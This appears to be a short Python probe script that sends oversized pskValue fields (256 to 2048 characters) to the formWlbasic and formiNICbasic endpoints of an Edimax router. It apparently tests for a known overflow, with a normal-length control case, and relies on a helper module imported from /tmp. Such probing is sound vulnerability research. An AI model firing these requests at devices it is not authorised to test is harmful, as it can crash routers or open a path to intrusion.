import sys
sys.path.insert(0, '/tmp')
import edimax_known_cve_probe2 as p
p.OUT = '/tmp/edimax-pskvalue-probe.json'
cases = []
base_body = 'method=2&ssid=testssid&wpaCipher=2&pskFormat=0&band=4&isApply='
for fn in ('formWlbasic','formiNICbasic'):
    for n in (256, 512, 1024, 2048):
        cases.append({'name':f'{fn}_method2_pskValue_{n}','path':f'/goform/{fn}','body':base_body+f'&pskValue={"A"*n}','markers':[]})
    cases.append({'name':f'{fn}_method2_pskValue_normal_control','path':f'/goform/{fn}','body':base_body+'&pskValue=12345678','markers':[]})
p.CASES = cases
p.main()
